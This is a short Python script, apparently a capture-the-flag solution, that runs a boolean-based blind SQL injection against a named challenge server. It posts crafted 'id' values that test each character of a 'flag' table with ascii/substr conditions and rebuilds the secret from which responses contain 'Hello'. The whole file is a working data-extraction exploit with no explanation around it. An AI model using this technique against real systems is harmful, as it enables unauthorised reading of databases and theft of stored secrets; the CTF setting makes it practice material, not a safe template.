import requests
import string
res=""
url="http://node4.anna.nssnode.cn:25270/"
for i in range(1,60):
    for j in string.printable:
        sql='if(ascii(substr((select(flag)from(flag)),{0},1))={1},1,2)'.format(i,ord(j))
        post={"id":sql}
        result=requests.post(url=url,data=post)
        if 'Hello' in result.text:
            res+=j
            print(res)
        else:
          continue

